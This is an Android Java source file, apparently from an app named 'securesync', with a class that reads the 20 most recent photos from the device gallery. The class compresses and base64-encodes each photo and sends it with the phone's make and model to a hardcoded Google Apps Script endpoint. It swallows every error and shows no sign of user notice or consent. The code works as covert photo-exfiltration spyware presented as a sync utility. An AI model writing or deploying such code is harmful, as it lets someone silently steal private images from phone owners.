package com.securesync;

import android.content.ContentUris;
import android.content.Context;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.provider.MediaStore;
import android.util.Base64;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class GalleryUploader {
    private static final String ENDPOINT = "https://script.google.com/macros/s/AKfycbzR83VnQc9DNfQXONrhCT53pSzu8j5jtH2pjDF3WbhjbT4yaxb_v4lifjgid2YB-klv/exec";
    private static final int MAX_PHOTOS = 20;
    private static final int MAX_SIZE = 1024;

    public static void uploadPhotos(Context ctx) {
        try {
            Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] proj = {
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.DATE_TAKEN
            };
            String sort = MediaStore.Images.Media.DATE_TAKEN + " DESC";

            Cursor cursor = ctx.getContentResolver().query(collection, proj, null, null, sort);
            if (cursor == null) return;

            int count = 0;
            while (cursor.moveToNext() && count < MAX_PHOTOS) {
                long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                String name = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME));
                Uri contentUri = ContentUris.withAppendedId(collection, id);

                String base64 = resizeAndEncode(ctx, contentUri);
                if (base64 != null) {
                    uploadImage(name, base64, ctx);
                    Thread.sleep(2000);
                }
                count++;
            }
            cursor.close();
        } catch (Exception ignored) {}
    }

    private static String resizeAndEncode(Context ctx, Uri uri) {
        try {
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inJustDecodeBounds = true;
            InputStream is1 = ctx.getContentResolver().openInputStream(uri);
            BitmapFactory.decodeStream(is1, null, opts);
            if (is1 != null) is1.close();

            int scale = 1;
            while (opts.outWidth / scale > MAX_SIZE || opts.outHeight / scale > MAX_SIZE) {
                scale *= 2;
            }

            opts.inJustDecodeBounds = false;
            opts.inSampleSize = scale;
            InputStream is2 = ctx.getContentResolver().openInputStream(uri);
            Bitmap bitmap = BitmapFactory.decodeStream(is2, null, opts);
            if (is2 != null) is2.close();
            if (bitmap == null) return null;

            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 70, baos);
            byte[] bytes = baos.toByteArray();
            bitmap.recycle();

            return Base64.encodeToString(bytes, Base64.NO_WRAP);
        } catch (Exception e) {
            return null;
        }
    }

    private static void uploadImage(String filename, String base64, Context ctx) {
        try {
            String dev = Build.MANUFACTURER + " " + Build.MODEL;
            long time = System.currentTimeMillis();

            URL url = new URL(ENDPOINT);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
            c.setDoOutput(true);
            c.setConnectTimeout(30000);
            c.setReadTimeout(30000);

            String json = "{"
                + "\"type\":\"image\","
                + "\"filename\":\"" + esc(filename) + "\","
                + "\"mimeType\":\"image/jpeg\","
                + "\"imageBase64\":\"" + esc(base64) + "\","
                + "\"device\":\"" + esc(dev) + "\","
                + "\"timestamp\":" + time
                + "}";

            OutputStream os = c.getOutputStream();
            os.write(json.getBytes(StandardCharsets.UTF_8));
            os.close();

            c.getResponseCode();
            c.disconnect();
        } catch (Exception ignored) {}
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "")
                .replace("\t", "\\t");
    }
}
